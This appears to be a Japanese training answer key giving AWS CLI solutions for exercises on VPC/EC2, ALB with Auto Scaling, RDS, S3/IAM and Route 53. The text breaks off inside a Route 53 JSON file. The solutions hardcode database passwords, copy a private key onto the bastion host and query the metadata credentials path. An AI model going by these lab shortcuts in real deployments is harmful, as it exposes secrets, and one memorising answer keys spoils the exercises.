<!--SEC a139-->
## 解答例 お題 139 VPC の設計と EC2

ADMIN の AWS CLI（IAM ユーザー minato-admin の資格情報）で作る例です。シェル変数（$VPC など）は同じ端末で続けて使います。コンソールで作るときの画面の流れは手順書の「AWS 編」にあります。サンドボックスでは web1 が 10.139.11.10、web2 が 10.139.12.10 になります。

1. ADMIN の AWS CLI と資格情報を確かめる

ADMIN：

```
aws --version
aws sts get-caller-identity --output text
```

2. VPC 10.139.0.0/16・サブネット 4 つ・IGW・NAT ゲートウェイ 2 つ・ルートテーブル 3 つ・S3 のゲートウェイ型エンドポイント

ADMIN：

```
VPC=$(aws ec2 create-vpc --cidr-block 10.139.0.0/16 --tag-specifications 'ResourceType=vpc,Tags=[{Key=Name,Value=minato-vpc}]' --query Vpc.VpcId --output text)
aws ec2 modify-vpc-attribute --vpc-id $VPC --enable-dns-hostnames '{"Value":true}'
PUBA=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.1.0/24 --availability-zone ap-northeast-1a --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=public-a}]' --query Subnet.SubnetId --output text)
PUBC=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.2.0/24 --availability-zone ap-northeast-1c --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=public-c}]' --query Subnet.SubnetId --output text)
PRIA=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.11.0/24 --availability-zone ap-northeast-1a --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=private-a}]' --query Subnet.SubnetId --output text)
PRIC=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.12.0/24 --availability-zone ap-northeast-1c --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=private-c}]' --query Subnet.SubnetId --output text)
IGW=$(aws ec2 create-internet-gateway --tag-specifications 'ResourceType=internet-gateway,Tags=[{Key=Name,Value=minato-igw}]' --query InternetGateway.InternetGatewayId --output text)
aws ec2 attach-internet-gateway --internet-gateway-id $IGW --vpc-id $VPC
PUBRT=$(aws ec2 create-route-table --vpc-id $VPC --tag-specifications 'ResourceType=route-table,Tags=[{Key=Name,Value=public-rt}]' --query RouteTable.RouteTableId --output text)
aws ec2 create-route --route-table-id $PUBRT --destination-cidr-block 0.0.0.0/0 --gateway-id $IGW
aws ec2 associate-route-table --route-table-id $PUBRT --subnet-id $PUBA
aws ec2 associate-route-table --route-table-id $PUBRT --subnet-id $PUBC
EIPA=$(aws ec2 allocate-address --domain vpc --tag-specifications 'ResourceType=elastic-ip,Tags=[{Key=Name,Value=nat-a-eip}]' --query AllocationId --output text)
EIPC=$(aws ec2 allocate-address --domain vpc --tag-specifications 'ResourceType=elastic-ip,Tags=[{Key=Name,Value=nat-c-eip}]' --query AllocationId --output text)
NATA=$(aws ec2 create-nat-gateway --subnet-id $PUBA --allocation-id $EIPA --tag-specifications 'ResourceType=natgateway,Tags=[{Key=Name,Value=nat-a}]' --query NatGateway.NatGatewayId --output text)
NATC=$(aws ec2 create-nat-gateway --subnet-id $PUBC --allocation-id $EIPC --tag-specifications 'ResourceType=natgateway,Tags=[{Key=Name,Value=nat-c}]' --query NatGateway.NatGatewayId --output text)
aws ec2 wait nat-gateway-available --nat-gateway-ids $NATA $NATC
RTA=$(aws ec2 create-route-table --vpc-id $VPC --tag-specifications 'ResourceType=route-table,Tags=[{Key=Name,Value=private-rt-a}]' --query RouteTable.RouteTableId --output text)
RTC=$(aws ec2 create-route-table --vpc-id $VPC --tag-specifications 'ResourceType=route-table,Tags=[{Key=Name,Value=private-rt-c}]' --query RouteTable.RouteTableId --output text)
aws ec2 create-route --route-table-id $RTA --destination-cidr-block 0.0.0.0/0 --nat-gateway-id $NATA
aws ec2 create-route --route-table-id $RTC --destination-cidr-block 0.0.0.0/0 --nat-gateway-id $NATC
aws ec2 associate-route-table --route-table-id $RTA --subnet-id $PRIA
aws ec2 associate-route-table --route-table-id $RTC --subnet-id $PRIC
aws ec2 create-vpc-endpoint --vpc-id $VPC --service-name com.amazonaws.ap-northeast-1.s3 --route-table-ids $RTA $RTC --tag-specifications 'ResourceType=vpc-endpoint,Tags=[{Key=Name,Value=s3-gw}]' --query VpcEndpoint.VpcEndpointId --output text
```

3. セキュリティグループ bastion-sg・web-sg、ネットワーク ACL private-acl、キーペア minato-key

ADMIN：

```
BSG=$(aws ec2 create-security-group --group-name bastion-sg --description bastion --vpc-id $VPC --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $BSG --protocol tcp --port 22 --cidr 198.51.100.2/32
aws ec2 authorize-security-group-ingress --group-id $BSG --protocol tcp --port 22 --cidr 3.112.23.0/29
WSG=$(aws ec2 create-security-group --group-name web-sg --description web --vpc-id $VPC --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $WSG --protocol tcp --port 80 --cidr 10.139.0.0/16
aws ec2 authorize-security-group-ingress --group-id $WSG --protocol tcp --port 22 --source-group $BSG
ACL=$(aws ec2 create-network-acl --vpc-id $VPC --tag-specifications 'ResourceType=network-acl,Tags=[{Key=Name,Value=private-acl}]' --query NetworkAcl.NetworkAclId --output text)
aws ec2 create-network-acl-entry --network-acl-id $ACL --ingress --rule-number 100 --protocol -1 --cidr-block 10.139.0.0/16 --rule-action allow
aws ec2 create-network-acl-entry --network-acl-id $ACL --ingress --rule-number 110 --protocol tcp --port-range From=1024,To=65535 --cidr-block 0.0.0.0/0 --rule-action allow
aws ec2 create-network-acl-entry --network-acl-id $ACL --egress --rule-number 100 --protocol -1 --cidr-block 0.0.0.0/0 --rule-action allow
AIDA=$(aws ec2 describe-network-acls --filters Name=association.subnet-id,Values=$PRIA --query "NetworkAcls[0].Associations[?SubnetId=='$PRIA'].NetworkAclAssociationId" --output text)
aws ec2 replace-network-acl-association --association-id $AIDA --network-acl-id $ACL
AIDC=$(aws ec2 describe-network-acls --filters Name=association.subnet-id,Values=$PRIC --query "NetworkAcls[0].Associations[?SubnetId=='$PRIC'].NetworkAclAssociationId" --output text)
aws ec2 replace-network-acl-association --association-id $AIDC --network-acl-id $ACL
aws ec2 create-key-pair --key-name minato-key --query KeyMaterial --output text > minato-key.pem
chmod 400 minato-key.pem
```

4. IAM ロール web-role（インスタンスプロファイル）、ユーザーデータ、最新の AMI

ADMIN：

```
cat > ec2-trust.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": { "Service": "ec2.amazonaws.com" },
      "Action": "sts:AssumeRole"
    }
  ]
}
EOF
aws iam create-role --role-name web-role --assume-role-policy-document file://ec2-trust.json --query Role.Arn --output text
aws iam attach-role-policy --role-name web-role --policy-arn arn:aws:iam::aws:policy/AmazonSSMManagedInstanceCore
aws iam attach-role-policy --role-name web-role --policy-arn arn:aws:iam::aws:policy/AmazonS3ReadOnlyAccess
aws iam create-instance-profile --instance-profile-name web-role --query InstanceProfile.Arn --output text
aws iam add-role-to-instance-profile --instance-profile-name web-role --role-name web-role
cat > web.sh <<'EOF'
#!/bin/bash
dnf install -y httpd
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 300")
AZ=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/placement/availability-zone)
echo "$(hostname -s) $AZ" > /var/www/html/index.html
systemctl enable --now httpd
EOF
AMI=$(aws ssm get-parameter --name /aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64 --query Parameter.Value --output text)
echo $AMI
```

5. bastion（Elastic IP）・web1（1a）・web2（1c）を起動する

ADMIN：

```
BASTION=$(aws ec2 run-instances --image-id $AMI --instance-type t3.micro --key-name minato-key --subnet-id $PUBA --security-group-ids $BSG --metadata-options HttpTokens=required --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=bastion}]' --query 'Instances[0].InstanceId' --output text)
BEIP=$(aws ec2 allocate-address --domain vpc --tag-specifications 'ResourceType=elastic-ip,Tags=[{Key=Name,Value=bastion-eip}]' --query AllocationId --output text)
aws ec2 wait instance-running --instance-ids $BASTION
aws ec2 associate-address --instance-id $BASTION --allocation-id $BEIP --output text
aws ec2 run-instances --image-id $AMI --instance-type t3.small --key-name minato-key --subnet-id $PRIA --security-group-ids $WSG --iam-instance-profile Name=web-role --metadata-options HttpTokens=required --user-data file://web.sh --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=web1}]' --query 'Instances[0].InstanceId' --output text
aws ec2 run-instances --image-id $AMI --instance-type t3.small --key-name minato-key --subnet-id $PRIC --security-group-ids $WSG --iam-instance-profile Name=web-role --metadata-options HttpTokens=required --user-data file://web.sh --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=web2}]' --query 'Instances[0].InstanceId' --output text
aws ec2 describe-instances --filters Name=instance-state-name,Values=running --query 'Reservations[].Instances[].[Tags[?Key==`Name`]|[0].Value,Placement.AvailabilityZone,PrivateIpAddress,PublicIpAddress]' --output text
```

6. ADMIN → bastion → web1・web2 の HTTP を確かめる

ADMIN：

```
BIP=$(aws ec2 describe-addresses --filters Name=tag:Name,Values=bastion-eip --query 'Addresses[0].PublicIp' --output text)
ls -l minato-key.pem
ssh -i minato-key.pem ec2-user@$BIP
```

bastion：

```
hostname
curl -s http://10.139.11.10/
curl -s http://10.139.12.10/
exit
```

7. 鍵を bastion に送り、web1 の中から確かめる（NAT 経由の dnf・ロール・IMDSv2・S3 エンドポイント）

ADMIN：

```
scp -i minato-key.pem minato-key.pem ec2-user@$BIP:~/
ssh -i minato-key.pem ec2-user@$BIP
```

bastion：

```
chmod 400 minato-key.pem
ssh -i minato-key.pem ec2-user@10.139.11.10
```

web1：

```
hostname
sudo dnf -y install nano
aws sts get-caller-identity --query Arn --output text
aws ec2 describe-vpcs --query Vpcs[0].CidrBlock --output text; echo rc=$?
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')
curl -s -o /dev/null -w '%{http_code}\n' http://169.254.169.254/latest/meta-data/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo
curl -s -m 5 -o /dev/null -w '%{http_code}\n' https://s3.ap-northeast-1.amazonaws.com/
exit
exit
```

<!--SEC a140-->
## 解答例 お題 140 ALB と Auto Scaling

お題 139 の VPC に、ALB・ターゲットグループ・起動テンプレート・Auto Scaling グループを ADMIN の AWS CLI で作る例です。

1. alb-sg を作り、web-sg の 80 番を alb-sg からだけにする。ターゲットグループ web-tg・ALB web-alb・リスナー・/admin/* のルール

ADMIN：

```
VPC=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
PUBA=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=public-a --query 'Subnets[0].SubnetId' --output text)
PUBC=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=public-c --query 'Subnets[0].SubnetId' --output text)
PRIA=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-a --query 'Subnets[0].SubnetId' --output text)
PRIC=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-c --query 'Subnets[0].SubnetId' --output text)
WSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=web-sg --query 'SecurityGroups[0].GroupId' --output text)
echo $VPC $PUBA $PUBC $PRIA $PRIC $WSG
ASG_SG=$(aws ec2 create-security-group --group-name alb-sg --description alb --vpc-id $VPC --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $ASG_SG --protocol tcp --port 80 --cidr 0.0.0.0/0
aws ec2 revoke-security-group-ingress --group-id $WSG --protocol tcp --port 80 --cidr 10.139.0.0/16
aws ec2 authorize-security-group-ingress --group-id $WSG --protocol tcp --port 80 --source-group $ASG_SG
TG=$(aws elbv2 create-target-group --name web-tg --protocol HTTP --port 80 --vpc-id $VPC --health-check-path /health --health-check-interval-seconds 10 --healthy-threshold-count 2 --matcher HttpCode=200 --query 'TargetGroups[0].TargetGroupArn' --output text)
ALB=$(aws elbv2 create-load-balancer --name web-alb --subnets $PUBA $PUBC --security-groups $ASG_SG --query 'LoadBalancers[0].LoadBalancerArn' --output text)
LIS=$(aws elbv2 create-listener --load-balancer-arn $ALB --protocol HTTP --port 80 --default-actions Type=forward,TargetGroupArn=$TG --query 'Listeners[0].ListenerArn' --output text)
aws elbv2 create-rule --listener-arn $LIS --priority 10 --conditions Field=path-pattern,Values='/admin/*' --actions 'Type=fixed-response,FixedResponseConfig={StatusCode=403,ContentType=text/plain,MessageBody=forbidden}' --query 'Rules[0].Priority' --output text
DNS=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].DNSName' --output text)
echo $DNS
```

2. 起動テンプレート web-lt（ユーザーデータで httpd と /health）、Auto Scaling グループ web-asg（2 AZ・2〜4 台・ELB のヘルスチェック）、CPU 50% のターゲット追跡

ADMIN：

```
cat > web.sh <<'EOF'
#!/bin/bash
dnf install -y httpd
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 300")
ID=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-id)
AZ=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/placement/availability-zone)
echo "$ID $AZ" > /var/www/html/index.html
echo ok > /var/www/html/health
systemctl enable --now httpd
EOF
UD=$(base64 -w0 web.sh)
AMI=$(aws ssm get-parameter --name /aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64 --query Parameter.Value --output text)
cat > lt.json <<EOF
{
  "ImageId": "$AMI",
  "InstanceType": "t3.small",
  "KeyName": "minato-key",
  "SecurityGroupIds": ["$WSG"],
  "IamInstanceProfile": {"Name": "web-role"},
  "MetadataOptions": {"HttpTokens": "required"},
  "UserData": "$UD",
  "TagSpecifications": [{"ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "web-asg"}]}]
}
EOF
aws ec2 create-launch-template --launch-template-name web-lt --version-description v1 --launch-template-data file://lt.json --query 'LaunchTemplate.LaunchTemplateId' --output text
aws autoscaling create-auto-scaling-group --auto-scaling-group-name web-asg --launch-template LaunchTemplateName=web-lt,Version='$Latest' --min-size 2 --max-size 4 --desired-capacity 2 --vpc-zone-identifier "$PRIA,$PRIC" --target-group-arns $TG --health-check-type ELB --health-check-grace-period 60
aws autoscaling put-scaling-policy --auto-scaling-group-name web-asg --policy-name cpu50 --policy-type TargetTrackingScaling --target-tracking-configuration '{"PredefinedMetricSpecification":{"PredefinedMetricType":"ASGAverageCPUUtilization"},"TargetValue":50.0}' --query 'Alarms[].AlarmName' --output text
aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names web-asg --query 'AutoScalingGroups[0].Instances[].[InstanceId,AvailabilityZone,LifecycleState,HealthStatus]' --output text
```

3. ターゲットの状態と振り分け、/admin/* の 403 を確かめる

ADMIN：

```
aws elbv2 describe-target-health --target-group-arn $TG --query 'TargetHealthDescriptions[].[Target.Id,TargetHealth.State]' --output text
for i in 1 2 3 4; do curl -s http://$DNS/; done
curl -s -o /dev/null -w '%{http_code}\n' http://$DNS/admin/x
curl -s http://$DNS/admin/x; echo
curl -sI http://$DNS/ | head -3
```

web-asg のインスタンス：

```
tail -1 /var/log/httpd/access_log
```

4. 1 台の httpd を止めて、ELB のヘルスチェックで入れ替わるのを確かめる

web-asg のインスタンス：

```
systemctl stop httpd
```

ADMIN：

```
aws elbv2 describe-target-health --target-group-arn $TG --query 'TargetHealthDescriptions[].[Target.Id,TargetHealth.State,TargetHealth.Reason]' --output text
aws autoscaling describe-scaling-activities --auto-scaling-group-name web-asg --max-items 3 --query 'Activities[].[Description,Cause]' --output text
aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names web-asg --query 'AutoScalingGroups[0].Instances[].InstanceId' --output text
```

5. 負荷をかけて 4 台に増えるのを確かめる

web-asg のインスタンス（1 台目）：

```
sudo dnf install -y stress-ng >/dev/null 2>&1; stress-ng --cpu 2 --timeout 600s &
```

web-asg のインスタンス（2 台目）：

```
sudo dnf install -y stress-ng >/dev/null 2>&1; stress-ng --cpu 2 --timeout 600s &
```

ADMIN：

```
aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names web-asg --query 'AutoScalingGroups[0].[DesiredCapacity,length(Instances)]' --output text
aws autoscaling describe-scaling-activities --auto-scaling-group-name web-asg --max-items 2 --query 'Activities[].Cause' --output text
```

<!--SEC a141-->
## 解答例 お題 141 RDS（Multi-AZ）

DB 用のサブネット・サブネットグループ・SG を作り、RDS for MySQL を Multi-AZ で作る例です。エンドポイント（minato-db.＜ID＞.ap-northeast-1.rds.amazonaws.com）は describe-db-instances で確かめて使います（下では `$DBH`・`$ROH`）。

1. DB 用サブネット db-a・db-c と db-rt、DB サブネットグループ、rds-sg、Multi-AZ の MySQL minato-db

ADMIN：

```
VPC=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
WSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=web-sg --query 'SecurityGroups[0].GroupId' --output text)
DBA=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.21.0/24 --availability-zone ap-northeast-1a --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=db-a}]' --query Subnet.SubnetId --output text)
DBC=$(aws ec2 create-subnet --vpc-id $VPC --cidr-block 10.139.22.0/24 --availability-zone ap-northeast-1c --tag-specifications 'ResourceType=subnet,Tags=[{Key=Name,Value=db-c}]' --query Subnet.SubnetId --output text)
DBRT=$(aws ec2 create-route-table --vpc-id $VPC --tag-specifications 'ResourceType=route-table,Tags=[{Key=Name,Value=db-rt}]' --query RouteTable.RouteTableId --output text)
aws ec2 associate-route-table --route-table-id $DBRT --subnet-id $DBA --output text
aws ec2 associate-route-table --route-table-id $DBRT --subnet-id $DBC --output text
aws rds create-db-subnet-group --db-subnet-group-name minato-db-subnets --db-subnet-group-description 'minato db' --subnet-ids $DBA $DBC --query 'DBSubnetGroup.Subnets[].SubnetAvailabilityZone.Name' --output text
RSG=$(aws ec2 create-security-group --group-name rds-sg --description rds --vpc-id $VPC --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $RSG --protocol tcp --port 3306 --source-group $WSG
aws rds create-db-instance --db-instance-identifier minato-db --engine mysql --db-instance-class db.t3.micro --allocated-storage 20 --master-username admin --master-user-password 'Minato#DB2026' --db-name appdb --db-subnet-group-name minato-db-subnets --vpc-security-group-ids $RSG --multi-az --no-publicly-accessible --backup-retention-period 7 --deletion-protection --query 'DBInstance.DBInstanceStatus' --output text
aws rds wait db-instance-available --db-instance-identifier minato-db
aws rds describe-db-instances --db-instance-identifier minato-db --query 'DBInstances[0].[Endpoint.Address,AvailabilityZone,SecondaryAvailabilityZone,MultiAZ]' --output text
```

2. web1 に mariadb105 を入れ、エンドポイントでつないでテーブルを作る（間違ったパスワードは拒否）

ADMIN：

```
aws rds describe-db-instances --db-instance-identifier minato-db --query 'DBInstances[0].Endpoint.Address' --output text
```

web1：

```
DBH=minato-db.＜ID＞.ap-northeast-1.rds.amazonaws.com   # ＜ID＞は ADMIN で確かめたエンドポイントのとおり
dnf install -y mariadb105 >/dev/null 2>&1; echo rc=$?
getent hosts $DBH
mysql -h $DBH -u admin -p'Minato#DB2026' appdb -e "CREATE TABLE orders (id INT PRIMARY KEY, item VARCHAR(20)); INSERT INTO orders VALUES (1,'apple'); SELECT * FROM orders;"
mysql -h $DBH -u admin -pwrongpass appdb -e 'select 1'; echo rc=$?
```

3. bastion（bastion-sg）からは 3306 に届かないことを確かめる

bastion：

```
DBH=minato-db.＜ID＞.ap-northeast-1.rds.amazonaws.com
timeout 3 bash -c "echo > /dev/tcp/$DBH/3306" 2>&1; echo rc=$?
```

4. フェイルオーバーを伴う再起動。同じエンドポイントのまま IP と AZ が変わり、データは残る

ADMIN：

```
aws rds reboot-db-instance --db-instance-identifier minato-db --force-failover --query 'DBInstance.DBInstanceStatus' --output text
aws rds describe-db-instances --db-instance-identifier minato-db --query 'DBInstances[0].[AvailabilityZone,SecondaryAvailabilityZone]' --output text
aws rds describe-events --source-identifier minato-db --source-type db-instance --query 'Events[].Message' --output text
```

web1：

```
getent hosts $DBH
mysql -h $DBH -u admin -p'Minato#DB2026' appdb -e 'SELECT item FROM orders'
```

5. リードレプリカ minato-db-ro・手動スナップショット・削除保護

ADMIN：

```
aws rds create-db-instance-read-replica --db-instance-identifier minato-db-ro --source-db-instance-identifier minato-db --query 'DBInstance.DBInstanceStatus' --output text
aws rds describe-db-instances --db-instance-identifier minato-db-ro --query 'DBInstances[0].[Endpoint.Address,ReadReplicaSourceDBInstanceIdentifier]' --output text
aws rds create-db-snapshot --db-instance-identifier minato-db --db-snapshot-identifier minato-db-snap1 --query 'DBSnapshot.Status' --output text
aws rds delete-db-instance --db-instance-identifier minato-db --skip-final-snapshot; echo rc=$?
```

web1：

```
mysql -h $DBH -u admin -p'Minato#DB2026' appdb -e "INSERT INTO orders VALUES (2,'banana')"
ROH=minato-db-ro.＜ID＞.ap-northeast-1.rds.amazonaws.com
mysql -h $ROH -u admin -p'Minato#DB2026' appdb -e 'SELECT item FROM orders'
mysql -h $ROH -u admin -p'Minato#DB2026' appdb -e "INSERT INTO orders VALUES (3,'x')"
```

6. （発展）PostgreSQL の RDS も作って psql でつなぐ

ADMIN：

```
aws rds create-db-instance --db-instance-identifier minato-pg --engine postgres --db-instance-class db.t3.micro --allocated-storage 20 --master-username postgres --master-user-password 'Minato#PG2026' --db-name appdb --db-subnet-group-name minato-db-subnets --vpc-security-group-ids $RSG --query 'DBInstance.Engine' --output text
aws ec2 authorize-security-group-ingress --group-id $RSG --protocol tcp --port 5432 --source-group $WSG
aws rds describe-db-instances --db-instance-identifier minato-pg --query 'DBInstances[0].Endpoint.Address' --output text
```

web1：

```
PGH=minato-pg.＜ID＞.ap-northeast-1.rds.amazonaws.com   # describe-db-instances で確かめたエンドポイント
dnf install -y postgresql15 >/dev/null 2>&1
PGPASSWORD='Minato#PG2026' psql -h $PGH -U postgres -d appdb -c '\conninfo'
```

<!--SEC a142-->
## 解答例 お題 142 S3 と IAM

バケットを作り、web-role の権限・バケットポリシー・エンドポイントのポリシー・IAM ユーザーで「だれが・どこから・何を」できるかを絞る例です（ADMIN の /root/site がサイトの中身）。

1. バケット minato-assets-123456789012（パブリックアクセスはすべてブロック・バージョニング）、site を web/ に、report.txt を share/ に

ADMIN：

```
B=minato-assets-123456789012
aws s3api create-bucket --bucket $B --create-bucket-configuration LocationConstraint=ap-northeast-1 --output text
aws s3api get-public-access-block --bucket $B --output text
aws s3api put-bucket-versioning --bucket $B --versioning-configuration Status=Enabled
aws s3 sync site s3://$B/web/
aws s3 cp report.txt s3://$B/share/
aws s3 ls s3://$B --recursive
```

2. web-role の S3 を web/ の読み取りだけに、バケットポリシー（web/ はエンドポイント経由だけ・HTTP は拒否）、エンドポイントのポリシー（このバケットと Amazon Linux のリポジトリ）

ADMIN：

```
cat > web-s3.json <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {"Effect": "Allow", "Action": "s3:ListBucket", "Resource": "arn:aws:s3:::$B", "Condition": {"StringLike": {"s3:prefix": ["web/*"]}}},
    {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::$B/web/*"}
  ]
}
EOF
aws iam create-policy --policy-name web-s3-read --policy-document file://web-s3.json --query Policy.Arn --output text
aws iam attach-role-policy --role-name web-role --policy-arn arn:aws:iam::123456789012:policy/web-s3-read
aws iam detach-role-policy --role-name web-role --policy-arn arn:aws:iam::aws:policy/AmazonS3ReadOnlyAccess
aws iam list-attached-role-policies --role-name web-role --query 'AttachedPolicies[].PolicyName' --output text
EP=$(aws ec2 describe-vpc-endpoints --filters Name=service-name,Values=com.amazonaws.ap-northeast-1.s3 --query 'VpcEndpoints[0].VpcEndpointId' --output text)
echo $EP
cat > bucket-policy.json <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {"Sid": "WebOnlyViaVpce", "Effect": "Deny", "Principal": "*", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::$B/web/*",
     "Condition": {"StringNotEquals": {"aws:SourceVpce": "$EP"}}},
    {"Sid": "DenyInsecureTransport", "Effect": "Deny", "Principal": "*", "Action": "s3:*", "Resource": ["arn:aws:s3:::$B", "arn:aws:s3:::$B/*"],
     "Condition": {"Bool": {"aws:SecureTransport": "false"}}}
  ]
}
EOF
aws s3api put-bucket-policy --bucket $B --policy file://bucket-policy.json
cat > ep-policy.json <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {"Effect": "Allow", "Principal": "*", "Action": "s3:*", "Resource": ["arn:aws:s3:::$B", "arn:aws:s3:::$B/*"]},
    {"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::al2023-repos-ap-northeast-1-de612dc2/*"}
  ]
}
EOF
aws ec2 modify-vpc-endpoint --vpc-endpoint-id $EP --policy-document file://ep-policy.json --output text
```

3. グループ developers と IAM ユーザー dev-tanaka（dev/ だけ）

ADMIN：

```
aws iam create-group --group-name developers --query Group.Arn --output text
cat > dev-s3.json <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {"Effect": "Allow", "Action": "s3:ListBucket", "Resource": "arn:aws:s3:::$B", "Condition": {"StringLike": {"s3:prefix": ["dev/*"]}}},
    {"Effect": "Allow", "Action": ["s3:GetObject", "s3:PutObject", "s3:DeleteObject"], "Resource": "arn:aws:s3:::$B/dev/*"}
  ]
}
EOF
aws iam create-policy --policy-name dev-s3 --policy-document file://dev-s3.json --query Policy.Arn --output text
aws iam attach-group-policy --group-name developers --policy-arn arn:aws:iam::123456789012:policy/dev-s3
aws iam create-user --user-name dev-tanaka --query User.Arn --output text
aws iam add-user-to-group --user-name dev-tanaka --group-name developers
KEY=$(aws iam create-access-key --user-name dev-tanaka --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text)
AK=$(echo "$KEY" | awk '{print $1}'); SK=$(echo "$KEY" | awk '{print $2}')
aws configure set aws_access_key_id $AK --profile tanaka
aws configure set aws_secret_access_key $SK --profile tanaka
aws configure set region ap-northeast-1 --profile tanaka
aws sts get-caller-identity --profile tanaka --query Arn --output text
echo test > memo.txt
aws s3 cp memo.txt s3://$B/dev/memo.txt --profile tanaka
aws s3 cp memo.txt s3://$B/web/memo.txt --profile tanaka; echo rc=$?
aws s3 ls s3://$B/dev/ --profile tanaka
aws s3 ls s3://$B/ --profile tanaka; echo rc=$?
```

4. ADMIN から：web/ は外から読めない（明示的な拒否）、署名付き URL

ADMIN：

```
aws s3 ls s3://$B/web/
aws s3 cp s3://$B/web/index.html -; echo rc=$?
curl -s -o /dev/null -w '%{http_code}\n' http://$B.s3.ap-northeast-1.amazonaws.com/share/report.txt
URL=$(aws s3 presign s3://$B/share/report.txt --expires-in 600)
curl -s "$URL"
```

5. web1 から：エンドポイント経由で web/ だけ読める、dnf も動く

web1：

```
aws s3 cp s3://minato-assets-123456789012/web/index.html -
aws s3 cp s3://minato-assets-123456789012/share/report.txt -; echo rc=$?
aws s3 ls s3://minato-assets-123456789012/web/
dnf install -y nano | tail -1; echo dnf=$?
```

6. エンドポイントのポリシーからリポジトリのバケットを外すと dnf が止まる（確かめたら戻す）

ADMIN：

```
cat > ep2.json <<EOF
{"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Principal": "*", "Action": "s3:*", "Resource": ["arn:aws:s3:::$B", "arn:aws:s3:::$B/*"]}]}
EOF
aws ec2 modify-vpc-endpoint --vpc-endpoint-id $EP --policy-document file://ep2.json --output text
```

web1：

```
dnf clean all >/dev/null 2>&1
dnf install -y mariadb105; echo dnf=$?
```

ADMIN：

```
aws ec2 modify-vpc-endpoint --vpc-endpoint-id $EP --policy-document file://ep-policy.json --output text
```

7. バージョニングで古い版が残る

ADMIN：

```
echo '<h1>minato web v2</h1>' > site/index.html
aws s3 sync site s3://$B/web/
aws s3api list-object-versions --bucket $B --prefix web/index.html --query 'length(Versions)'
```

<!--SEC a143-->
## 解答例 お題 143 Route 53

登録済みのドメイン minato-shop.jp のパブリックホストゾーンに、ヘルスチェック付きのフェイルオーバー・エイリアス・MX・TXT を作り、プライベートホストゾーン minato.internal も作る例です。

1. ヘルスチェック web-alb-hc（ALB の /health）、www のフェイルオーバー（プライマリ＝ALB、セカンダリ＝sorry）、頂点のエイリアス、MX・TXT

ADMIN：

```
ZID=$(aws route53 list-hosted-zones-by-name --dns-name minato-shop.jp --query 'HostedZones[0].Id' --output text)
echo $ZID
ALB=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].DNSName' --output text)
SORRY=$(aws ec2 describe-addresses --filters Name=tag:Name,Values=sorry-eip --query 'Addresses[0].PublicIp' --output text)
echo $ALB $SORRY
HC=$(aws route53 create-health-check --caller-reference web-alb-hc-1 --health-check-config Type=HTTP,FullyQualifiedDomainName=$ALB,Port=80,ResourcePath=/health,RequestInterval=10,FailureThreshold=2 --query HealthCheck.Id --output text)
aws route53 get-health-check-status --health-check-id $HC --query 'HealthCheckObservations[0].StatusReport.Status' --output text
cat > www.json <<EOF
{"Changes": [
 {"Action": "CREATE", "ResourceRecordSet": {"Name": "www.minato-shop.jp", "Type": "A", "SetIdentifier": "primary", "Failover": "PRIMARY", "HealthCheckId": "$HC",
   "AliasTarget": {"HostedZoneId": "Z14GRHDCWA56QT", "DNSName": "dualstack.$ALB", "EvaluateTargetHealth": true}}},
